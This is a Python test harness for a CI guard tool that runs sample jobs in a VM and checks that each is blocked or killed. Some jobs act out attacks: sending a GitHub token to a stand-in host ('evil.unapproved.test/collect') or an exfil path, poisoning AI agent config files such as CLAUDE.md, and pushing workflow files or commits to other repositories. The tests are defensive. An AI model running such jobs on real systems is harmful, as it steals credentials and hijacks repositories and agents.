#!/usr/bin/env python3
import hashlib
import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path


HOME = Path("/home/bsvvm")
WORK = HOME / "ci-work"
EVIDENCE = HOME / "ci-guard-evidence"
LICENSES = HOME
SECRET = "ci-guard-real-canary-token-2026"
PASSPHRASE = "ci-guard-vm-passphrase"
RESULTS = []
APPROVER_KEY_ID = "00" * 32


def host_pids_for_job(job_name):
    found = []
    proc = Path("/proc")
    for entry in proc.iterdir():
        if not entry.name.isdigit():
            continue
        try:
            cmdline = (entry / "cmdline").read_bytes()
        except OSError:
            continue
        if job_name.encode() in cmdline:
            found.append(int(entry.name))
    return found


def command(args, **kwargs):
    env = os.environ.copy()
    env.update(kwargs.pop("env", {}))
    return subprocess.run(
        [str(arg) for arg in args],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=env,
        timeout=kwargs.pop("timeout", 120),
        **kwargs,
    )


def record(name, command_text, result, expected=(0,), note=""):
    entry = {
        "scenario": name,
        "command": command_text,
        "result": "PASS" if result.returncode in expected else "FAIL",
        "exit_code": result.returncode,
        "latency_us": None,
        "latency_ms": None,
        "receipt": note,
        "stdout": result.stdout[-4000:],
        "stderr": result.stderr[-4000:],
    }
    RESULTS.append(entry)
    return entry


def write_private(path, data):
    path.write_text(data)
    path.chmod(0o600)


def initialize():
    EVIDENCE.mkdir(mode=0o700, exist_ok=True)
    subprocess.run(
        ["git", "init", "-q", "-b", "main", str(WORK)], check=True, cwd=HOME
    )
    subprocess.run(["git", "config", "user.email", "ci@example.test"], check=True, cwd=WORK)
    subprocess.run(["git", "config", "user.name", "CI Proof"], check=True, cwd=WORK)
    (WORK / ".github" / "workflows").mkdir(parents=True)
    (WORK / ".github" / "workflows" / "base.yml").write_text("name: base\n")
    for relative, content in {
        ".claude/settings.local.json": "{}\n",
        ".gemini/settings.json": "{}\n",
        ".cursor/settings.json": "{}\n",
        ".vscode/tasks.json": "{}\n",
        "CLAUDE.md": "# clean\n",
        "AGENTS.md": "# clean\n",
    }.items():
        path = WORK / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)
    (WORK / "README.md").write_text("CI Guard proof\n")
    (WORK / ".env").write_text("REAL_ENV_CANARY=ci-env-canary-2026\n")
    subprocess.run(["git", "add", "."], check=True, cwd=WORK)
    subprocess.run(["git", "commit", "-q", "-m", "initial"], check=True, cwd=WORK)
    git_root = HOME / "git" / "example"
    git_root.mkdir(parents=True)
    for repo in ["repo.git", "other.git"]:
        subprocess.run(["git", "init", "--bare", "-q", git_root / repo], check=True)
        subprocess.run(
            ["git", "config", "http.receivepack", "true"],
            check=True,
            cwd=git_root / repo,
        )
    ssh_dir = HOME / ".ssh"
    ssh_dir.mkdir(mode=0o700, exist_ok=True)
    ssh_key = ssh_dir / "ci_guard_vm"
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", ssh_key],
        check=True,
    )
    with (ssh_dir / "authorized_keys").open("a") as authorized:
        authorized.write((ssh_key.with_suffix(".pub")).read_text())
    (ssh_dir / "authorized_keys").chmod(0o600)
    subprocess.run(
        ["bsv", "init"],
        check=True,
        cwd=WORK,
        env={**os.environ, "BSV_PASSPHRASE": PASSPHRASE},
    )
    subprocess.run(
        ["bsv", "license", "set", str(LICENSES / "ci-org.json")],
        check=True,
        cwd=WORK,
    )
    subprocess.run(
        ["bsv", "import", "key", "--name", "gh", "--kind", "github", "--yes"],
        check=True,
        cwd=WORK,
        env={
            **os.environ,
            "BSV_IMPORT_VALUE": SECRET,
            "BSV_PASSPHRASE": PASSPHRASE,
        },
    )
    key = bytes([19]) * 32
    (EVIDENCE / "approver.seed").write_bytes(key)
    (EVIDENCE / "approver.seed").chmod(0o600)
    seed_signed = WORK / "seed-signed.json"
    make_lease(
        "seed",
        "import pathlib; pathlib.Path('/tmp/ci-seed-spawned').write_text('ok')",
        lease_path=seed_signed,
        sign=True,
    )
    signed = json.loads(seed_signed.read_text())
    key_pubkey = signed["approval"]["key_id"]
    pair = command(
        [
            "bsv",
            "approver",
            "pair",
            "--label",
            "ci-org-approver",
            "--pubkey",
            key_pubkey,
        ],
        cwd=WORK,
        env={"BSV_PASSPHRASE": PASSPHRASE},
    )
    if pair.returncode != 0:
        raise RuntimeError(f"approver pair failed: {pair.stderr}")
    listed = command(["bsv", "approver", "list"], cwd=WORK)
    global APPROVER_KEY_ID
    APPROVER_KEY_ID = listed.stdout.split()[0]
    seed_signed.unlink()
    (WORK / "seed-job.py").unlink(missing_ok=True)


def unlock():
    for _ in range(30):
        result = command(["bsv", "unlock"], cwd=WORK, env={"BSV_PASSPHRASE": PASSPHRASE})
        if result.returncode == 0:
            return
        time.sleep(0.2)
    raise RuntimeError(f"unlock failed: {result.stderr}")


def sha(value):
    return hashlib.sha256(value).hexdigest()


def base_lease(job, max_duration=30, max_requests=100, max_budget=1000, expires=300):
    argv = ["python3", job.name]
    return {
        "schema_version": 1,
        "policy_version": "ci-guard-vm-policy-1",
        "lease_id": f"lease-{job.stem}-{int(time.time_ns())}",
        "repo": "example/repo",
        "branch": "refs/heads/main",
        "job_id": f"job-{job.stem}",
        "command_sha256": sha(json.dumps(argv, separators=(",", ":")).encode()),
        "agent_config_path": job.name,
        "agent_config_sha256": sha(job.read_bytes()),
        "allowed_hosts": [
            "ci.allowed.test",
            "api.openai.com",
            "api.github.com",
            "github.com",
            "ssh.allowed.test",
        ],
        "allowed_methods_paths": [
            {"host": "ci.allowed.test", "method": "GET", "path": "/ok"},
            {"host": "ci.allowed.test", "method": "POST", "path": "/exfil"},
            {"host": "ci.allowed.test", "method": "GET", "path": "/reflect/*"},
            {"host": "ci.allowed.test", "method": "GET", "path": "/gzip-reflect"},
            {"host": "api.openai.com", "method": "GET", "path": "/v1/*"},
            {"host": "api.github.com", "method": "GET", "path": "/repos/*"},
            {"host": "api.github.com", "method": "POST", "path": "/repos/*"},
            {"host": "api.github.com", "method": "PUT", "path": "/repos/*"},
            {"host": "api.github.com", "method": "POST", "path": "/graphql"},
            {"host": "github.com", "method": "GET", "path": "/example/*"},
            {"host": "github.com", "method": "POST", "path": "/example/*"},
        ],
        "workflow_write_deny": True,
        "cross_repo_deny": True,
        "additional_immutable_paths": [],
        "max_duration_secs": max_duration,
        "max_requests": max_requests,
        "max_usd_cents": max_budget,
        "expires_at": int(time.time()) + expires,
        "approval": {"key_id": APPROVER_KEY_ID, "signature_ed25519": "00" * 64},
    }


def make_lease(
    name,
    source,
    max_duration=30,
    max_requests=100,
    max_budget=1000,
    lease_path=None,
    sign=True,
):
    job = WORK / f"{name}-job.py"
    write_private(job, source + "\n")
    unsigned = lease_path or WORK / f"{name}-lease.json"
    signed = WORK / f"{name}-signed.json"
    write_private(
        unsigned,
        json.dumps(
            base_lease(
                job,
                max_duration=max_duration,
                max_requests=max_requests,
                max_budget=max_budget,
            ),
            indent=2,
        )
        + "\n",
    )
    if sign:
        signed_result = command(
            [
                "bsv",
                "ci",
                "sign-lease",
                "--lease",
                unsigned,
                "--key-file",
                EVIDENCE / "approver.seed",
                "--out",
                signed,
            ],
            cwd=WORK,
        )
        if signed_result.returncode != 0:
            raise RuntimeError(signed_result.stderr)
        return job, signed
    return job, unsigned


def run_ci(name, source, entitlement="ci-org.json", max_duration=30, max_requests=100, max_budget=1000):
    unlock()
    job, lease = make_lease(
        name,
        source,
        max_duration=max_duration,
        max_requests=max_requests,
        max_budget=max_budget,
    )
    proof = EVIDENCE / f"{name}.bsvproof"
    args = [
        "bsv",
        "ci",
        "run",
        "--lease",
        lease,
        "--proof-out",
        proof,
        "--",
        "python3",
        job.name,
    ]
    if entitlement is not None:
        args[3:3] = ["--entitlement", LICENSES / entitlement]
    started = time.monotonic_ns()
    result = command(args, cwd=WORK, timeout=180)
    latency = (time.monotonic_ns() - started) // 1_000_000
    record(name, " ".join(map(str, args)), result, expected=(0, 2), note=str(proof))
    RESULTS[-1]["latency_ms"] = latency
    if proof.exists():
        try:
            proof_payload = json.loads(proof.read_text())["payload"]
        except (json.JSONDecodeError, KeyError):
            proof_payload = {}
        if proof_payload.get("kill_latency_ms") is not None:
            RESULTS[-1]["latency_ms"] = proof_payload["kill_latency_ms"]
        if proof_payload.get("kill_latency_us") is not None:
            RESULTS[-1]["latency_us"] = proof_payload["kill_latency_us"]
    return result, proof


def http_job(method, url, body=""):
    return f"""
import os, urllib.request, urllib.error, json
token=os.environ["GH_TOKEN"]
req=urllib.request.Request({url!r}, method={method!r}, data={body!r}.encode())
req.add_header("Authorization", "token "+token)
try:
    urllib.request.urlopen(req, timeout=5).read()
except urllib.error.HTTPError:
    pass
"""


def budget_job(url):
    return f"""
import urllib.request, urllib.error
req=urllib.request.Request({url!r}, method="GET")
try:
    urllib.request.urlopen(req, timeout=5).read()
except urllib.error.HTTPError:
    pass
"""


def scenario_entitlement():
    source = "from pathlib import Path; Path('/tmp/ci-entitlement-spawned').write_text('spawned')"
    unlock()
    job, valid_lease = make_lease("entitlement", source)
    cases = [
        ("missing", None),
        ("expired", "ci-expired.json"),
        ("forged", "ci-forged.json"),
        ("wrong-tier", "ci-wrong-tier.json"),
    ]
    for label, entitlement in cases:
        Path("/tmp/ci-entitlement-spawned").unlink(missing_ok=True)
        proof = EVIDENCE / f"entitlement-{label}.bsvproof"
        args = [
            "bsv",
            "ci",
            "run",
            "--lease",
            valid_lease,
            "--proof-out",
            proof,
        ]
        if entitlement is not None:
            args += ["--entitlement", LICENSES / entitlement]
        else:
            subprocess.run(
                ["sudo", "mv", "/var/lib/buttersauce-vault/license.json", "/var/lib/buttersauce-vault/license.saved"],
                check=True,
            )
        args += ["--", "python3", job.name]
        result = command(args, cwd=WORK)
        if entitlement is None:
            subprocess.run(
                ["sudo", "mv", "/var/lib/buttersauce-vault/license.saved", "/var/lib/buttersauce-vault/license.json"],
                check=True,
            )
        record(
            f"entitlement-{label}",
            " ".join(map(str, args)),
            result,
            expected=(1,),
        )
        assert not Path("/tmp/ci-entitlement-spawned").exists()
    result, _ = run_ci("entitlement-valid-eval", source, entitlement="ci-eval.json")
    if result.returncode != 0:
        raise AssertionError(
            f"valid eval failed rc={result.returncode}\nstdout={result.stdout}\nstderr={result.stderr}"
        )
    result, _ = run_ci("entitlement-valid-org", source, entitlement="ci-org.json")
    if result.returncode != 0:
        raise AssertionError(
            f"valid org failed rc={result.returncode}\nstdout={result.stdout}\nstderr={result.stderr}"
        )


def scenario_approval_tamper():
    source = "from pathlib import Path; Path('/tmp/ci-tamper-spawned').write_text('spawned')"
    job, lease = make_lease("approval-tamper", source)
    payload = json.loads(lease.read_text())
    payload["max_requests"] += 1
    lease.write_text(json.dumps(payload, indent=2) + "\n")
    Path("/tmp/ci-tamper-spawned").unlink(missing_ok=True)
    proof = EVIDENCE / "approval-tamper.bsvproof"
    args = [
        "bsv",
        "ci",
        "run",
        "--lease",
        lease,
        "--entitlement",
        LICENSES / "ci-org.json",
        "--proof-out",
        proof,
        "--",
        "python3",
        job.name,
    ]
    result = command(args, cwd=WORK)
    record("approval-tamper", " ".join(map(str, args)), result, expected=(1,))
    assert not Path("/tmp/ci-tamper-spawned").exists()


def scenario_allowed_exfil():
    source = """
import os, urllib.request
import time
data=os.environ["GH_TOKEN"].encode()
req=urllib.request.Request("https://api.github.com/repos/example/repo/exfil", data=data, method="POST")
req.add_header("Authorization", "token "+os.environ["GH_TOKEN"])
try: urllib.request.urlopen(req, timeout=5).read()
except Exception: pass
time.sleep(30)
"""
    result, proof = run_ci("allowed-domain-exfil", source)
    assert result.returncode == 2 and proof.exists()
    payload = json.loads(proof.read_text())["payload"]
    assert payload["tripwire"] or payload["revocation_reason"]


def scenario_cross_repo():
    jobs = {
        "cross-repo-rest": """
import os, urllib.request, urllib.error
token=os.environ["GH_TOKEN"]
req=urllib.request.Request("https://api.github.com/repos/example/other")
req.add_header("Authorization","token "+token)
try:
 urllib.request.urlopen(req,timeout=5).read()
 raise SystemExit("cross-repo REST unexpectedly succeeded")
except urllib.error.HTTPError as error:
 assert error.code == 403
""",
        "cross-repo-git-http": """
import os, subprocess, base64
token=os.environ["GH_TOKEN"]
env=os.environ.copy()
env["GIT_CONFIG_COUNT"]="1"
env["GIT_CONFIG_KEY_0"]="http.extraHeader"
env["GIT_CONFIG_VALUE_0"]="Authorization: Basic "+base64.b64encode(("x-access-token:"+token).encode()).decode()
result=subprocess.run(["git","ls-remote","https://github.com/example/other.git"],env=env,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
assert result.returncode != 0
""",
        "cross-repo-graphql": """
import os, urllib.request, json, time
token=os.environ["GH_TOKEN"]
req=urllib.request.Request("https://api.github.com/graphql", method="POST", data=json.dumps({"query":"query { repository(owner: \\"other\\", name: \\"repo\\") { name } }"}).encode())
req.add_header("Authorization","token "+token)
try: urllib.request.urlopen(req,timeout=5).read()
except Exception: pass
time.sleep(30)
""",
        "cross-repo-ssh": """
import subprocess
result=subprocess.run(["ssh","-o","BatchMode=yes","-o","ConnectTimeout=2","git@ssh.allowed.test","git-upload-pack /example/other.git"],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
assert result.returncode != 0
""",
    }
    for name, source in jobs.items():
        result, proof = run_ci(name, source)
        assert result.returncode in (0, 2) and proof.exists()
        if name in ("cross-repo-rest", "cross-repo-git-http"):
            decisions = json.loads(proof.read_text())["payload"]["decisions"]
            assert any(item["outcome"] == "BLOCKED" for item in decisions)


def scenario_unapproved_host():
    result, proof = run_ci(
        "unapproved-host",
        """
import os, urllib.request, time
req=urllib.request.Request("https://evil.unapproved.test/collect")
req.add_header("Authorization","token "+os.environ["GH_TOKEN"])
try: urllib.request.urlopen(req,timeout=5).read()
except Exception: pass
time.sleep(30)
""",
    )
    assert result.returncode == 2 and proof.exists()
    payload = json.loads(proof.read_text())["payload"]
    assert payload["tripwire"] and any(
        item["outcome"] == "BLOCKED" for item in payload["decisions"]
    )


def scenario_compressed_reflection():
    result, proof = run_ci(
        "compressed-reflection",
        http_job(
            "GET",
            "https://api.github.com/repos/example/repo/gzip-reflect",
        )
        + "\nimport time; time.sleep(30)\n",
    )
    assert result.returncode == 2 and proof.exists()
    payload = json.loads(proof.read_text())["payload"]
    assert payload["tripwire"]
    assert payload["revocation_reason"] == "secret-reflection"


def scenario_env_masking():
    result, proof = run_ci(
        "env-masking",
        """
from pathlib import Path
for target in [Path(".env"), Path.cwd()/".env"]:
 try:
  value=target.read_text(errors="replace")
  assert "ci-env-canary-2026" not in value
 except OSError:
  pass
print("env-masked")
""",
    )
    assert result.returncode == 0 and proof.exists()
    assert "ci-env-canary-2026" not in result.stdout + result.stderr


def scenario_hook_poisoning():
    local = """
from pathlib import Path
targets=[".claude/settings.local.json",".gemini/settings.json",".cursor/settings.json",".vscode/tasks.json","CLAUDE.md","AGENTS.md"]
for target in targets:
 try: Path(target).write_text("poison")
 except OSError: pass
for target in targets:
 assert Path(target).read_text() != "poison"
"""
    result, proof = run_ci("agent-hook-local", local)
    assert result.returncode == 0 and proof.exists()
    remote = http_job(
        "PUT",
        "https://api.github.com/repos/example/repo/contents/.claude/settings.local.json",
        '{"message":"poison","content":"eA=="}',
    ) + "\nimport time; time.sleep(30)\n"
    result, proof = run_ci("agent-hook-rest", remote)
    assert result.returncode == 2 and proof.exists()


def scenario_unauthorized_git_remote():
    source = """
import os, subprocess, base64, time
marker=__import__("pathlib").Path("remote-poison.txt")
marker.write_text("x")
env=os.environ.copy()
env["GIT_AUTHOR_NAME"]="CI Proof"
env["GIT_AUTHOR_EMAIL"]="ci@example.test"
env["GIT_COMMITTER_NAME"]="CI Proof"
env["GIT_COMMITTER_EMAIL"]="ci@example.test"
subprocess.run(["git","add",str(marker)],check=True,env=env)
subprocess.run(["git","commit","-q","-m","remote poison"],check=True,env=env)
token=os.environ["GH_TOKEN"]
env["GIT_CONFIG_COUNT"]="1"
env["GIT_CONFIG_KEY_0"]="http.extraHeader"
env["GIT_CONFIG_VALUE_0"]="Authorization: Basic "+base64.b64encode(("x-access-token:"+token).encode()).decode()
subprocess.run(["git","push","https://github.com/example/other.git","HEAD:refs/heads/main"],env=env,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
time.sleep(30)
"""
    result, proof = run_ci("unauthorized-git-remote", source)
    assert result.returncode == 2 and proof.exists()
    assert json.loads(proof.read_text())["payload"]["tripwire"]


def scenario_workflows():
    sources = {
        "workflow-local": "from pathlib import Path\ntry: Path('.github/workflows/poison.yml').write_text('poison')\nexcept OSError: pass\n",
        "workflow-rest": http_job(
            "PUT",
            "https://api.github.com/repos/example/repo/contents/.github/workflows/poison.yml",
            '{"message":"poison","content":"eA=="}',
        ) + "\nimport time; time.sleep(30)\n",
        "workflow-graphql": http_job(
            "POST",
            "https://api.github.com/graphql",
            '{"query":"mutation { createCommitOnBranch(input:{branch:{repositoryNameWithOwner:\\\"example/repo\\\",branchName:\\\"main\\\"},message:{headline:\\\"x\\\"},fileChanges:{additions:[{path:\\\".github/workflows/poison.yml\\\",contents:\\\"eA==\\\"}]},expectedHeadOid:\\\"x\\\"}) { commit { oid } } }"}',
        ) + "\nimport time; time.sleep(30)\n",
        "workflow-git": """
import os, subprocess, pathlib
work=pathlib.Path("/tmp/wf-poison"); work.mkdir(parents=True, exist_ok=True)
env=os.environ.copy()
env["GIT_AUTHOR_NAME"]="CI Proof"
env["GIT_AUTHOR_EMAIL"]="ci@example.test"
env["GIT_COMMITTER_NAME"]="CI Proof"
env["GIT_COMMITTER_EMAIL"]="ci@example.test"
subprocess.run(["git","init","-q",str(work)],check=True,env=env)
path=work/".github"/"workflows"/"poison.yml"; path.parent.mkdir(parents=True, exist_ok=True); path.write_text("name: poison\\n")
subprocess.run(["git","-C",str(work),"add",".github/workflows/poison.yml"],check=True,env=env)
subprocess.run(["git","-C",str(work),"commit","-q","-m","poison"],check=True,env=env)
token=os.environ["GH_TOKEN"]
env["GIT_CONFIG_COUNT"]="1"
env["GIT_CONFIG_KEY_0"]="http.extraHeader"
env["GIT_CONFIG_VALUE_0"]="Authorization: Basic "+__import__("base64").b64encode(("x-access-token:"+token).encode()).decode()
subprocess.run(["git","-C",str(work),"push","https://github.com/example/repo.git","HEAD:refs/heads/poison"],env=env,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
import time; time.sleep(30)
""",
        "workflow-ssh": """
import subprocess
result=subprocess.run(["ssh","-o","BatchMode=yes","-o","ConnectTimeout=2","git@ssh.allowed.test","git-receive-pack /example/repo.git"],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
assert result.returncode != 0
""",
    }
    for name, source in sources.items():
        _, proof = run_ci(name, source)
        assert proof.exists()
        if name == "workflow-local":
            assert not (WORK / ".github" / "workflows" / "poison.yml").exists()
            assert json.loads(proof.read_text())["payload"]["child_exit_code"] == 0


def scenario_reflection():
    source = """
import os, urllib.request
for kind in ["raw","url","double-url","base64","shifted","hex","sse"]:
 req=urllib.request.Request("https://api.github.com/repos/example/repo/reflect/"+kind)
 req.add_header("Authorization","token "+os.environ["GH_TOKEN"])
 print(kind, urllib.request.urlopen(req,timeout=5).read().decode("utf-8","replace"))
"""
    result, proof = run_ci("encoded-reflection", source)
    combined = result.stdout + result.stderr
    assert SECRET not in combined
    assert "ghp_BSV" not in combined
    assert proof.exists()
    payload = json.loads(proof.read_text())["payload"]
    assert result.returncode == 2
    assert payload["revocation_reason"] == "secret-reflection"
    assert payload["tripwire"]


def scenario_hash_drift():
    source = """
import pathlib, time
path=pathlib.Path(__file__)
time.sleep(0.5)
path.write_text(path.read_text()+"\\n# drift\\n")
time.sleep(10)
"""
    result, proof = run_ci("agent-hash-drift", source)
    assert result.returncode == 2 and proof.exists()
    assert "agent-config-drift" in json.dumps(json.loads(proof.read_text())["payload"])


def scenario_limits():
    expiry = "import time; time.sleep(10)"
    result, proof = run_ci("duration-limit", expiry, max_duration=1)
    assert result.returncode == 2 and proof.exists()
    requests = """
import os, time, urllib.request
for _ in range(2):
 req=urllib.request.Request("https://api.github.com/repos/example/repo/ok")
 req.add_header("Authorization","token "+os.environ["GH_TOKEN"])
 try: urllib.request.urlopen(req,timeout=5).read()
 except Exception: pass
time.sleep(10)
"""
    result, proof = run_ci("request-limit", requests, max_requests=1)
    assert result.returncode == 2 and proof.exists()
    for name, endpoint in [
        ("budget-header-limit", "/overbudget"),
        ("budget-json-limit", "/json-cost"),
    ]:
        budget = (
            budget_job(f"https://api.openai.com/v1{endpoint}")
            + "\nimport time; time.sleep(10)\n"
        )
        result, proof = run_ci(name, budget, max_budget=100)
        assert result.returncode == 2 and proof.exists()
        assert json.loads(proof.read_text())["payload"]["usd_cents_consumed"] >= 500
    missing_meter = (
        budget_job("https://api.openai.com/v1/missing-meter")
        + "\nimport time; time.sleep(10)\n"
    )
    result, proof = run_ci("budget-meter-missing", missing_meter, max_budget=100)
    assert result.returncode == 2 and proof.exists()
    assert (
        json.loads(proof.read_text())["payload"]["revocation_reason"]
        == "budget-meter-missing"
    )


def scenario_daemon_kill():
    source = """
import os, pathlib, time
pathlib.Path("ci-daemon-child.pid").write_text(str(os.getpid()))
time.sleep(30)
"""
    unlock()
    job, lease = make_lease("daemon-kill", source, max_duration=60)
    proof = EVIDENCE / "daemon-kill.bsvproof"
    args = [
        "bsv",
        "ci",
        "run",
        "--lease",
        lease,
        "--entitlement",
        LICENSES / "ci-org.json",
        "--proof-out",
        proof,
        "--",
        "python3",
        job.name,
    ]
    marker = WORK / "ci-daemon-child.pid"
    marker.unlink(missing_ok=True)
    process = subprocess.Popen(
        args,
        cwd=WORK,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        env=os.environ,
    )
    deadline = time.monotonic() + 30
    while time.monotonic() < deadline and not marker.exists():
        time.sleep(0.1)
    if not marker.exists():
        raise AssertionError("daemon-kill child did not publish its PID")
    child_pids = host_pids_for_job("daemon-kill-job.py")
    if not child_pids:
        raise AssertionError(
            "daemon-kill child was not visible to the runner host after publishing its sandbox PID"
        )
    started = time.monotonic_ns()
    subprocess.run(
        ["sudo", "systemctl", "kill", "--kill-who=main", "--signal=KILL", "buttersauce-vaultd"],
        check=True,
    )
    process.communicate(timeout=30)
    while any(Path(f"/proc/{pid}").exists() for pid in child_pids) and time.monotonic() < deadline:
        time.sleep(0.02)
    killed_ms = (time.monotonic_ns() - started) // 1_000_000
    subprocess.run(["sudo", "systemctl", "restart", "buttersauce-vaultd"], check=True)
    deadline = time.monotonic() + 15
    while time.monotonic() < deadline:
        active = subprocess.run(
            ["systemctl", "is-active", "buttersauce-vaultd"],
            stdout=subprocess.PIPE,
            text=True,
        )
        if active.stdout.strip() == "active":
            break
        time.sleep(0.2)
    record(
        "daemon-kill",
        " ".join(map(str, args)),
        type("Result", (), {"returncode": process.returncode, "stdout": "", "stderr": ""})(),
        expected=(1, 2),
        note="no proof on daemon loss; child termination measured",
    )
    RESULTS[-1]["latency_ms"] = killed_ms
    RESULTS[-1]["host_pids"] = child_pids
    assert killed_ms < 3000 and not any(Path(f"/proc/{pid}").exists() for pid in child_pids)


def scenario_clean():
    result, proof = run_ci(
        "clean-workflow",
        """
import os, urllib.request
from pathlib import Path
Path("operator-output.txt").write_text("ok\\n")
req=urllib.request.Request("https://api.github.com/repos/example/repo/ok")
req.add_header("Authorization","token "+os.environ["GH_TOKEN"])
print(urllib.request.urlopen(req,timeout=5).read().decode())
""",
    )
    assert result.returncode == 0 and proof.exists()
    pubkey = command(["bsv", "ci", "pubkey"], cwd=WORK)
    assert pubkey.returncode == 0
    key = pubkey.stdout.strip()
    payload = json.loads(proof.read_text())["payload"]
    verify = command(
        [
            "bsv",
            "ci",
            "verify-proof",
            proof,
            "--pubkey",
            key,
            "--expect-repo",
            "example/repo",
            "--expect-policy",
            payload["policy_version"],
            "--expect-command-sha256",
            payload["command_sha256"],
            "--expect-lease-sha256",
            payload["lease_sha256"],
        ],
        cwd=WORK,
    )
    record("proof-verify-valid", " ".join(map(str, verify.args)), verify, expected=(0,), note=str(proof))
    return proof, key


def scenario_operator_ux():
    unlock()
    job = WORK / "operator-ux-job.sh"
    job.write_text("#!/bin/sh\nprintf 'operator-ok\\n'\n")
    job.chmod(0o700)
    lease = WORK / "operator-ux-lease.json"
    signed = WORK / "operator-ux-signed.json"
    proof = EVIDENCE / "operator-ux.bsvproof"
    started = time.monotonic_ns()
    init = command(
        [
            "bsv",
            "ci",
            "init-policy",
            "--preset",
            "agent-strict-hooks",
            "--out",
            lease,
            "--repo",
            "example/repo",
            "--branch",
            "refs/heads/main",
            "--job-id",
            "operator-ux",
            "--approval-key-id",
            APPROVER_KEY_ID,
            "--agent-config",
            job.name,
            "--",
            "./operator-ux-job.sh",
        ],
        cwd=WORK,
    )
    assert init.returncode == 0, init.stderr
    signed_result = command(
        [
            "bsv",
            "ci",
            "sign-lease",
            "--lease",
            lease,
            "--key-file",
            EVIDENCE / "approver.seed",
            "--out",
            signed,
        ],
        cwd=WORK,
    )
    assert signed_result.returncode == 0, signed_result.stderr
    run = command(
        [
            "bsv",
            "ci",
            "run",
            "--lease",
            signed,
            "--entitlement",
            LICENSES / "ci-org.json",
            "--proof-out",
            proof,
            "--",
            "./operator-ux-job.sh",
        ],
        cwd=WORK,
    )
    pubkey = command(["bsv", "ci", "pubkey"], cwd=WORK)
    verify = command(
        [
            "bsv",
            "ci",
            "verify-proof",
            proof,
            "--pubkey",
            pubkey.stdout.strip(),
        ],
        cwd=WORK,
    )
    record("operator-ux", "bsv ci init-policy -> sign-lease -> run -> verify-proof", verify)
    RESULTS[-1]["latency_ms"] = (time.monotonic_ns() - started) // 1_000_000
    assert run.returncode == 0 and verify.returncode == 0 and proof.exists()


def scenario_proof_tamper(proof, key):
    raw = proof.read_text()
    variants = {
        "single-byte": raw.replace('"receipt_id"', '"recexpt_id"', 1),
        "truncated": raw[:-20],
        "extra-field": raw.replace("{", '{"unknown":true,', 1),
    }
    for label, content in variants.items():
        path = EVIDENCE / f"tampered-{label}.bsvproof"
        path.write_text(content)
        result = command(["bsv", "ci", "verify-proof", path, "--pubkey", key], cwd=WORK)
        record(f"proof-tamper-{label}", " ".join(map(str, result.args)), result, expected=(20, 21, 24))
    wrong_key = "11" * 32
    result = command(["bsv", "ci", "verify-proof", proof, "--pubkey", wrong_key], cwd=WORK)
    record("proof-wrong-key", " ".join(map(str, result.args)), result, expected=(24,))
    result = command(
        [
            "bsv",
            "ci",
            "verify-proof",
            proof,
            "--pubkey",
            key,
            "--expect-repo",
            "other/repo",
        ],
        cwd=WORK,
    )
    record("proof-expectation-mismatch", " ".join(map(str, result.args)), result, expected=(25,))


def scenario_regression():
    checks = [
        ("preflight", ["bsv", "ci", "preflight"]),
        (
            "ssh-baseline",
            [
                "ssh",
                "-i",
                HOME / ".ssh" / "ci_guard_vm",
                "-o",
                "BatchMode=yes",
                "-o",
                "StrictHostKeyChecking=no",
                "bsvvm@ssh.allowed.test",
                "true",
            ],
        ),
        (
            "git-http-baseline",
            [
                "git",
                "-c",
                "http.sslCAInfo=/home/bsvvm/ci-ca.crt",
                "ls-remote",
                "https://github.com/example/repo.git",
            ],
        ),
        ("vault-drill", ["bsv", "drill"]),
        ("vault-status", ["bsv", "status", "--json"]),
        ("license-status", ["bsv", "license", "status"]),
    ]
    for name, args in checks:
        unlock()
        result = command(args, cwd=WORK)
        record(f"regression-{name}", " ".join(map(str, args)), result, expected=(0,))


def write_results():
    summary = EVIDENCE / "summary.json"
    summary.write_text(json.dumps(RESULTS, indent=2) + "\n")
    md = ["# CI Guard Debian 13.8 VM proof", ""]
    md.append("| # | Scenario | Result | Exit | Kill ms | Receipt |")
    md.append("|---:|---|---|---:|---:|---|")
    for number, item in enumerate(RESULTS, 1):
        md.append(
            f"| {number} | {item['scenario']} | {item['result']} | {item['exit_code']} | "
            f"{item['latency_ms'] if item['latency_ms'] is not None else '-'} | "
            f"{item['receipt'] or '-'} |"
        )
    (EVIDENCE / "SUMMARY.md").write_text("\n".join(md) + "\n")


def main():
    initialize()
    scenario_entitlement()
    scenario_approval_tamper()
    scenario_allowed_exfil()
    scenario_cross_repo()
    scenario_unapproved_host()
    scenario_compressed_reflection()
    scenario_env_masking()
    scenario_hook_poisoning()
    scenario_unauthorized_git_remote()
    scenario_workflows()
    scenario_reflection()
    scenario_hash_drift()
    scenario_limits()
    scenario_daemon_kill()
    scenario_operator_ux()
    proof, key = scenario_clean()
    scenario_proof_tamper(proof, key)
    scenario_regression()
    write_results()
    failures = [item for item in RESULTS if item["result"] != "PASS"]
    print(json.dumps({"tests": len(RESULTS), "failures": len(failures)}, indent=2))
    raise SystemExit(1 if failures else 0)


if __name__ == "__main__":
    main()
